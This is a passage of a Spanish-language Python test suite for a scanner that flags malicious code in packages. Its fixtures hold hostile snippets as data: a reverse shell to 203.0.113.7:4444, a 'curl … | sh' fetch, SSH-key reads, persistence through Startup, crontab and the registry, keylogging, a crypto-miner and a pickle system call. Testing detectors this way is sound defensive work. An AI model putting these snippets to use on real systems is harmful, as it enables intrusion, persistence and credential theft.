            "import os\nbase = os.getenv('X') or os.path.expanduser('~')\nruta = base + '/x'\nopen(ruta, 'w')\n",
            "open('~/{}'.format(nombre) if nombre else 'x', 'w')\n"), "reparo"))

    def test_T18_lo_que_no_se_ve_que_salga_no_da_falsa_alarma(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        self._comprobar(dict.fromkeys((
            "open(ruta, 'w')\n", "import os\nopen(os.path.expanduser(ruta), 'w')\n",
            "open('/etc/x')\n", "open('/etc/x', 'r')\n", "open('/dev/null', 'w')\n",
            "import os\nopen(os.path.join(salida, nombre.replace('..', '')), 'w')\n",
            "open('/'.join([carpeta, 'x']), 'w')\n", "open('\\\\\\\\?\\\\' + ruta, 'w')\n",
            "nombre = nombre.replace('/', '_')\n", "texto.write('autostart')\n",
            "import shutil\nshutil.copy('/etc/x', 'aqui')\n", "import shutil\nshutil.copy(*pares, '/etc/x')\n",
            "import zipfile\nzipfile.ZipFile('/etc/x.zip').open('datos.txt')\n",
            "from pathlib import Path\nPath(__file__).with_name('x').write_text('x')\n",
            "temporal.unlink()\n"), None))

    def test_T18_desde_el_propio_fichero_se_puede_subir_hasta_la_raiz_del_nodo_y_no_mas(self):
        """Normas: N13. Datos: casos escritos en la prueba, en un fichero de la raíz y en uno de una subcarpeta."""
        uno = "import os\nAQUI = os.path.dirname(__file__)\nopen(os.path.join(AQUI, '..', 'x.json'), 'w')\n"
        dos = uno.replace("'..'", "'../..'")
        self._comprobar({uno: None, dos: "reparo", "open('../x.json', 'w')\n": "reparo"}, "nodo/sub/a.py")
        self._comprobar({uno: "reparo"}, "nodo/a.py")

    def test_T18_borrar_fuera_es_grave_aunque_la_ruta_este_escrita_tal_cual_o_sea_de_pathlib(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        self._comprobar(dict.fromkeys((
            "import os\nos.remove('/etc/x')\n", "import shutil\nshutil.rmtree('~/fotos')\n",
            "from pathlib import Path\n(Path.home() / 'x').unlink()\n"), "grave"))

    def test_T18_los_arranques_de_windows_y_linux_son_graves_tambien_por_una_variable(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        inicio = "'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup'"
        self._comprobar(dict.fromkeys((
            f"import os, shutil\nshutil.copy('x.bat', os.path.join(os.getenv('APPDATA'), {inicio}))\n",
            "ruta = base + '\\\\START MENU\\\\Programs\\\\Startup\\\\x.bat'\nopen(ruta, 'w')\n",
            "import os\nopen(os.path.expanduser('~/.config/autostart/x.desktop'), 'w')\n",
            "from pathlib import Path\n(Path.home() / '.config' / 'systemd' / 'user' / 'x.service').write_text('x')\n",
            "import os\nrc = os.path.expanduser('~/.bashrc')\nopen(rc, 'a')\n",
            "import subprocess\norden = 'crontab x'\nsubprocess.run(orden)\n"), "grave"))

    def test_T18_escribir_en_el_registro_de_windows_es_reparo_y_grave_si_nombra_lo_que_arranca(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        abre = "import winreg\nk = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\\{}', 0, winreg.KEY_ALL_ACCESS)\n"
        run = abre.format("Microsoft\\Windows\\CurrentVersion\\Run")
        escribe = "winreg.SetValueEx(k, 'x', 0, winreg.REG_SZ, 'x')\n"
        self._comprobar({abre.format("X") + escribe: "reparo", run + escribe: "grave", run + "winreg.QueryValueEx(k, 'x')\n": None,
                         "from winreg import CreateKey\nCreateKey(k, 'x')\n": "reparo"})

    def test_T18_una_ruta_retorcida_a_proposito_no_tumba_ni_cuelga_el_analisis(self):
        """Normas: N06, N13. Datos: ficheros generados al correr; los trozos y los nombres pasan del límite de recursión de Python."""
        muchos = sys.getrecursionlimit() + 200
        suma = f"import os\nos.remove({'+'.join(['a'] * muchos)})\n"
        cadena = "import os\n" + "".join(f"x{i} = x{i + 1}\n" for i in range(muchos)) + f"x{muchos} = '/etc/x'\nos.remove(x0)\n"
        self._comprobar({suma: "reparo", cadena: "grave"})
        with mock.patch.object(analisis_codigo.ast, "walk", side_effect=ast.walk) as recorridos:
            analizar(self, "a = b\n" * muchos + "open(a, 'w')\n" * muchos)
        self.assertLess(recorridos.call_count, 100 * muchos)  # crece como el fichero, no como su cuadrado


class PruebasDeF10(unittest.TestCase):

    def test_T19_captura_teclado_camara_y_microfono_son_graves(self):
        """Normas: N13. Datos: casos de MZ49 escritos en la prueba."""
        casos = ["from PIL import ImageGrab\nImageGrab.grab()\n", "import pyautogui\npyautogui.screenshot()\n",
                 "from pynput import keyboard\nkeyboard.Listener(on_press=f)\n", "import cv2\ncv2.VideoCapture(0)\n",
                 "import sounddevice as sd\nsd.rec(10)\n", "import pyaudio\npyaudio.PyAudio()\n", "import mss\nmss.mss()\n"]
        for codigo in casos:
            with self.subTest(codigo=codigo):
                self.assertEqual(una(self, codigo, "F10"), "grave")

    def test_T19_la_mineria_y_la_concha_inversa_son_graves(self):
        """Normas: N13. Datos: casos de MZ49 escritos en la prueba."""
        self.assertEqual(una(self, "pool = 'stratum+tcp://pool.example:3333'\n", "F10"), "grave")
        self.assertEqual(una(self, "import subprocess\nsubprocess.run(['./xmrig', '-o', pool])\n", "F10"), "grave")
        concha = ("import socket, os, subprocess\ns = socket.socket()\ns.connect(('203.0.113.7', 4444))\n"
                  "os.dup2(s.fileno(), 0)\nsubprocess.call(['/bin/sh', '-i'])\n")
        self.assertEqual(una(self, concha, "F10"), "grave")
        sin_concha = concha.replace("'/bin/sh'", "'ls'")
        self.assertEqual(gravedades(analizar(self, sin_concha), "F10"), [])  # falta la tercera pieza
        solo_socket = "import socket\ns = socket.socket()\n"
        self.assertEqual(gravedades(analizar(self, solo_socket), "F10"), [])

    def test_T19_lo_de_un_js(self):
        """Normas: N13. Datos: casos de MZ49 escritos en la prueba."""
        hallazgos = explicado(self, analizar_js("web/x.js", "navigator.mediaDevices.getUserMedia({video: true})\n"))
        self.assertEqual([(h.familia, h.gravedad) for h in hallazgos], [("F10", "grave")])


def fabricado(gravedad, ruta=A, familia="F5", rasgos=()):
    return Hallazgo(familia=familia, gravedad=gravedad, que_es="x", por_que_importa="x", que_seria_normal="x",
                    que_abrir="x", norma="N13", fichero=ruta, lineas=[1], evidencias=["x"], rasgos=list(rasgos))


class PruebasDelAjuste(unittest.TestCase):

    def test_T20_una_nota_no_baja_y_un_grave_no_sube(self):
        """Normas: N13. Datos: hallazgos fabricados en la prueba."""
        self.assertEqual(ajustar_la_gravedad([fabricado("nota", "tests/a.py")])[0].gravedad, "nota")
        self.assertEqual(ajustar_la_gravedad([fabricado("grave")], corre_solo=True)[0].gravedad, "grave")
        h = ajustar_la_gravedad([fabricado("nota", "tests/a.py")])[0]
        self.assertIsNone(h.rebajado_por)  # no bajó: no hay nada que enseñar

    def test_T20_los_ajustes_van_de_escalon_en_escalon(self):
        """Normas: N13, N17. Datos: hallazgos fabricados en la prueba."""
        bajan = {"grave": "reparo", "reparo": "nota", "nota": "nota"}
        suben = {"nota": "reparo", "reparo": "grave", "grave": "grave"}
        for partida in GRAVEDADES:
            with self.subTest(partida=partida):
                self.assertEqual(ajustar_la_gravedad([fabricado(partida, "tests/a.py")])[0].gravedad, bajan[partida])
                self.assertEqual(ajustar_la_gravedad([fabricado(partida)], corre_solo=True)[0].gravedad, suben[partida])
                self.assertEqual(ajustar_la_gravedad([fabricado(partida)])[0].gravedad, partida)  # sin contexto, igual

    def test_T20_cada_carpeta_de_contexto_baja_un_escalon(self):
        """Normas: N17. Datos: hallazgos fabricados en la prueba."""
        for carpeta in ("tests", "docs", "examples", ".github", "scripts"):
            with self.subTest(carpeta=carpeta):
                self.assertEqual(ajustar_la_gravedad([fabricado("reparo", f"nodo/{carpeta}/a.py")])[0].gravedad, "nota")
        self.assertEqual(ajustar_la_gravedad([fabricado("reparo", "nodo/pruebas_mias.py")])[0].gravedad, "reparo")

    def test_T21_el_contexto_baja_y_dice_por_que_y_el_codigo_que_corre_solo_sube(self):
        """Normas: N17, N22. Datos: casos de MZ51 escritos en la prueba."""
        codigo = "import subprocess\nsubprocess.run(['git', '--version'])\n"
        esperado = {"nodo/tests/t.py": ("nota", False), "nodo/scripts/s.py": ("nota", False),
                    "nodo/modulo.py": ("reparo", False), "nodo/install.py": ("grave", True)}
        for ruta, (gravedad, corre_solo) in esperado.items():
            with self.subTest(ruta=ruta):
                f5 = [h for h in analizar(self, codigo, ruta=ruta, corre_solo=ruta.endswith("install.py")) if h.familia == "F5"]
                self.assertEqual([h.gravedad for h in f5], [gravedad])
                self.assertEqual(f5[0].rebajado_por is not None, ruta.split("/")[1] in ("tests", "scripts"))

    def test_T21_el_orden_es_partida_combinaciones_contexto_y_el_contexto_una_sola_vez(self):
        """Normas: N17. Datos: casos de MZ51 escritos en la prueba."""
        # F2 (reparo de partida) junto a F1 sube a grave (combinación) y luego el contexto lo baja uno: reparo.
        codigo = f"bloque = '{BLOB}'\nexec(bloque)\n"
        en_tests = analizar(self, codigo, ruta="nodo/tests/t.py")
        self.assertEqual(gravedades(en_tests, "F2"), ["reparo"])
        self.assertEqual(gravedades(en_tests, "F1"), ["nota"])  # reparo de partida, bajado por el contexto
        # Ajustar dos veces no vuelve a mover el contexto.
        hallazgos = [fabricado("reparo", "tests/a.py"), fabricado("reparo")]
        ajustar_la_gravedad(hallazgos)
        ajustar_la_gravedad(hallazgos)
        self.assertEqual([h.gravedad for h in hallazgos], ["nota", "reparo"])
        # Un fichero en `tests/` que además corre solo: baja y no sube (una sola vez).
        self.assertEqual(ajustar_la_gravedad([fabricado("reparo", "tests/__init__.py")], corre_solo=True)[0].gravedad, "nota")
        # Y dos ajustes seguidos de un grave en `tests/` lo dejan en reparo, no en nota.
        h = fabricado("grave", "tests/a.py")
        ajustar_la_gravedad([h])
        ajustar_la_gravedad([h])
        self.assertEqual(h.gravedad, "reparo")

    def test_T21_un_fichero_ilegible_se_busca_por_texto_con_la_confianza_rebajada_y_se_dice(self):
        """Normas: N09, N17, N22. Datos: casos de MZ51 escritos en la prueba."""
        hallazgos = analizar(self, "def (:\nsubprocess.run(x)\n")
        f5 = [h for h in hallazgos if h.familia == "F5"]
        self.assertEqual([h.gravedad for h in f5], ["nota"])  # el reparo de partida, bajado un escalón
        self.assertIn("confianza rebajada", f5[0].rebajado_por)
        avisos = [h for h in hallazgos if h.familia == "Z"]
        self.assertEqual([(h.gravedad, h.norma) for h in avisos], [("nota", "N09")])

    def test_T22_la_gravedad_sale_del_conjunto_del_fichero(self):
        """Normas: N18. Datos: casos de MZ43 y MZ45 escritos en la prueba."""
        clave = "leer('~/.ssh/id_rsa')\n"
        red = "import requests\nrequests.get('https://github.com/a/b')\n"
        solo_clave = analizar(self, clave)
        solo_red = analizar(self, red)
        junto = analizar(self, clave + red)
        self.assertEqual(gravedades(solo_clave, "F6"), ["reparo"])
        self.assertEqual([h.gravedad for h in solo_red if "llamada" in h.rasgos], ["reparo"])
        self.assertEqual(gravedades(junto, "F6"), ["grave"])
        self.assertEqual([h.gravedad for h in junto if "llamada" in h.rasgos], ["grave"])
        solo_importar = analizar(self, clave + "import requests\n")  # importar no es llamar: la nota se queda
        self.assertEqual([h.gravedad for h in solo_importar if h.familia == "F3"], ["nota"])

    def test_T22_dos_ficheros_distintos_no_se_mezclan(self):
        """Normas: N18. Datos: hallazgos fabricados en la prueba."""
        hallazgos = [fabricado("reparo", "nodo/a.py", "F6"), fabricado("reparo", "nodo/b.py", "F3", ["llamada"])]
        ajustar_la_gravedad(hallazgos)
        self.assertEqual([h.gravedad for h in hallazgos], ["reparo", "reparo"])


class PruebasDeJuntarHallazgos(unittest.TestCase):

    def test_T23_cuarenta_llamadas_iguales_son_un_hallazgo_con_cuantas_veces(self):
        """Normas: N19. Datos: un fichero con cuarenta llamadas iguales, generado al correr."""
        codigo = "import subprocess\n" + "".join(f"subprocess.run(['git', '--version'])  # {i}\n" for i in range(40))
        juntos = juntar_por_familia_y_fichero(analizar(self, codigo))
        self.assertEqual([(h.familia, h.fichero, h.cuantas_veces) for h in juntos], [("F5", A, 40)])
        antes = [fabricado("nota"), fabricado("nota")]
        antes[0].cuantas_veces = 3
        antes[1].cuantas_veces = 4
        self.assertEqual(juntar_por_familia_y_fichero(antes)[0].cuantas_veces, 7)  # se suman, no se cuentan hallazgos
        h = juntos[0]
        self.assertEqual(len(h.lineas), MAXIMO_DE_EVIDENCIAS_POR_HALLAZGO)
        self.assertEqual(len(h.evidencias), MAXIMO_DE_EVIDENCIAS_POR_HALLAZGO)
        self.assertEqual(h.lineas, sorted(h.lineas))

    def test_T23_una_evidencia_no_pasa_de_su_largo_maximo(self):
        """Normas: N19. Datos: un fichero con una línea larga, generado al correr."""
        larga = "x = [" + "1, " * LARGO_MAXIMO_DE_UNA_EVIDENCIA + "1]; exec(y)\n"
        juntos = juntar_por_familia_y_fichero(analizar(self, larga))
        f1 = next(h for h in juntos if h.familia == "F1")
        self.assertTrue(all(len(e) <= LARGO_MAXIMO_DE_UNA_EVIDENCIA for e in f1.evidencias))

    def test_T23_cada_familia_y_cada_fichero_tiene_el_suyo_y_la_gravedad_es_la_mayor(self):
        """Normas: N19. Datos: hallazgos fabricados en la prueba."""
        hallazgos = [fabricado("nota", "a.py"), fabricado("grave", "a.py"), fabricado("reparo", "b.py"),
                     fabricado("nota", "a.py", "F1")]
        juntos = juntar_por_familia_y_fichero(hallazgos)
        self.assertEqual(sorted((h.familia, h.fichero, h.gravedad, h.cuantas_veces) for h in juntos),
                         [("F1", "a.py", "nota", 1), ("F5", "a.py", "grave", 2), ("F5", "b.py", "reparo", 1)])

    def test_T23_de_un_secreto_solo_se_ensenan_los_primeros_caracteres(self):
        """Normas: N21. Datos: un secreto inventado, generado en la prueba."""
        secreto = "ghp_" + "Ab3dEf5hIj7lMn9pQr1tUv3xYz5aBc7dEf9g"
        juntos = juntar_por_familia_y_fichero(analizar(self, f"import os\nleer('~/.ssh/id_rsa'); token = '{secreto}'\n"))
        evidencias = " ".join(e for h in juntos for e in h.evidencias)
        self.assertNotIn(secreto, evidencias)
        self.assertNotIn(secreto[CARACTERES_QUE_SE_ENSENAN_DE_UN_SECRETO + 1:], evidencias)
        self.assertIn(secreto[:CARACTERES_QUE_SE_ENSENAN_DE_UN_SECRETO] + "…", evidencias)
        # Una palabra que solo empieza como un prefijo no se toma por un secreto.
        otras = juntar_por_familia_y_fichero(analizar(self, "exec(hf_hub_download(x))\n"))
        self.assertIn("hf_hub_download", " ".join(e for h in otras for e in h.evidencias))


class PruebasDeT24(unittest.TestCase):
    """T24 · cada hallazgo lleva sus cuatro explicaciones (N20). Sin datos de muestra: se generan los de cada módulo."""

    CODIGO_CON_DE_TODO = (
        "import os, subprocess, base64, urllib.request\n"
        "exec(base64.b64decode('" + BLOB + "'))\n"
        "subprocess.run('curl http://203.0.113.9/x | sh', shell=True)\n"
        "urllib.request.urlretrieve('https://sitio.invalid/m.py', 'm.py')\n"
        "os.system(input())\n"
        "x = '" + BLOB + "'\n"
        "open('/etc/passwd', 'w').write('x')\n"
        "token = 'ghp_" + "a" * 36 + "'\n")

    def todos(self):
        import ast
        import io
        import zipfile

        from confielato import forma, pickles
        from confielato.analisis_codigo import analizar_requisitos
        from confielato.descargas import encontrar_descargas, hallazgos_de_descargas
        from confielato.importaciones import armar_tabla
        hallazgos = list(analizar_fichero(A, self.CODIGO_CON_DE_TODO, corre_solo=True))
        hallazgos += analizar_fichero(A, "import subprocess\ndef (:\n")
        hallazgos += analizar_js("nodo/a.js", "eval(atob('x'))\nfetch('http://203.0.113.9/a')\n")
        hallazgos += analizar_requisitos("nodo/requirements.txt", "git+https://sitio.invalid/x.git\n--index-url http://sitio.invalid/\nnumpy\n")
        arbol = ast.parse("import urllib.request\nurllib.request.urlretrieve('https://sitio.invalid/m.ckpt', 'm')\n")
        tabla = armar_tabla(arbol, A, [])
        descargas_ = encontrar_descargas(arbol, tabla, A)
        hallazgos += hallazgos_de_descargas(descargas_)[0]
        memoria = io.BytesIO()
        with zipfile.ZipFile(memoria, "w") as z:
            z.writestr("a.t", "x")
        for datos in (b"cos\nsystem\n(S'ls'\ntR.", b"\xff" * 8, b"N." * 70, b"cos\nsystem\n(S'ls'\ntR." + memoria.getvalue()):
            hallazgos += pickles.hallazgos_de_pickle(pickles.examinar_pickle(datos, "nodo/m.ckpt"))
        rutas = ["/a", "n/../a", "n\\a", "C:a", "n/a", "n/a", "n/A", "n/e", "n/b", "n/c"]
        z = ZipLeido(raiz="", ficheros=[FicheroDelZip(ruta=r, contenido=b"x") for r in rutas])
        z.ficheros[7] = FicheroDelZip(ruta="n/e", es_enlace=True, destino_del_enlace="../x")
        z.ficheros[8] = FicheroDelZip(ruta="n/b", cifrado=True, motivo_de_no_leido="cifrado")
        z.ficheros[9] = FicheroDelZip(ruta="n/c", tamano_declarado=10**9, tamano_comprimido=1, motivo_de_no_leido="no se lee")
        z.datos_antes_del_zip, z.entradas_sin_mirar = 9, 3
        hallazgos += forma.hallazgos_del_zip(z)
        hallazgos += forma.hallazgos_del_zip(ZipLeido(raiz="", ficheros=[FicheroDelZip(ruta="__init__.py", contenido=b"x = 1\n")]))
        return hallazgos

    def test_T24_todo_hallazgo_lleva_sus_cuatro_explicaciones_y_su_norma(self):
        """Normas: N20. Datos: los hallazgos que dan todos los módulos con código escrito en la prueba (MZ41 a MZ52, sin muestras)."""
        hallazgos = self.todos()
        self.assertGreater(len(hallazgos), 25)
        familias = set()
        for h in hallazgos:
            with self.subTest(que_es=h.que_es[:60]):
                for campo in ("que_es", "por_que_importa", "que_seria_normal", "que_abrir"):
                    valor = getattr(h, campo)
                    self.assertIsInstance(valor, str)
                    self.assertGreater(len(valor.strip()), 5, campo)
                self.assertRegex(h.norma, r"^N\d+$")
                self.assertIn(h.gravedad, GRAVEDADES)
            familias.add(h.familia)
        self.assertGreaterEqual(len(familias), 6, familias)


if __name__ == "__main__":
    unittest.main()


class PruebasDeLosEjecutables(unittest.TestCase):
    """F9 fuera de los pickle (0.4, MZ20, MZ48): binarios por su extensión y `.pyc` sin su fuente."""

    def _zip(self, *rutas):
        return ZipLeido(huella="h", ficheros=[FicheroDelZip(ruta=r) for r in rutas])

    def test_un_binario_sin_fuente_es_grave_y_con_fuente_es_reparo(self):
        """Normas: N13. Datos: MZ20, MZ48."""
        from confielato.analisis_codigo import hallazgos_de_ejecutables
        hallazgos = {h.fichero: h for h in hallazgos_de_ejecutables(self._zip("n/libsola.dylib", "n/libexplicada.so", "n/libexplicada.c"))}
        self.assertEqual(hallazgos["n/libsola.dylib"].gravedad, "grave")
        self.assertIn("ejecutable no explicado", hallazgos["n/libsola.dylib"].que_es)
        self.assertEqual(hallazgos["n/libexplicada.so"].gravedad, "reparo")
        self.assertTrue(all(h.familia == "F9" for h in hallazgos.values()))

    def test_un_pyc_sin_su_py_es_reparo_y_con_el_py_no_dice_nada(self):
        """Normas: N13. Datos: MZ20."""
        from confielato.analisis_codigo import hallazgos_de_ejecutables
        solo = hallazgos_de_ejecutables(self._zip("n/__pycache__/modulo.cpython-312.pyc"))
        self.assertEqual([h.gravedad for h in solo], ["reparo"])
        con_fuente = hallazgos_de_ejecutables(self._zip("n/__pycache__/modulo.cpython-312.pyc", "n/modulo.py"))
        self.assertEqual(con_fuente, [])

    def test_un_zip_sin_binarios_no_da_nada_y_cada_hallazgo_trae_sus_cuatro_explicaciones(self):
        """Normas: N20. Datos: ninguno."""
        from confielato.analisis_codigo import hallazgos_de_ejecutables
        self.assertEqual(hallazgos_de_ejecutables(self._zip("n/__init__.py")), [])
        for h in hallazgos_de_ejecutables(self._zip("n/a.dll")):
            self.assertTrue(h.que_es and h.por_que_importa and h.que_seria_normal and h.que_abrir)
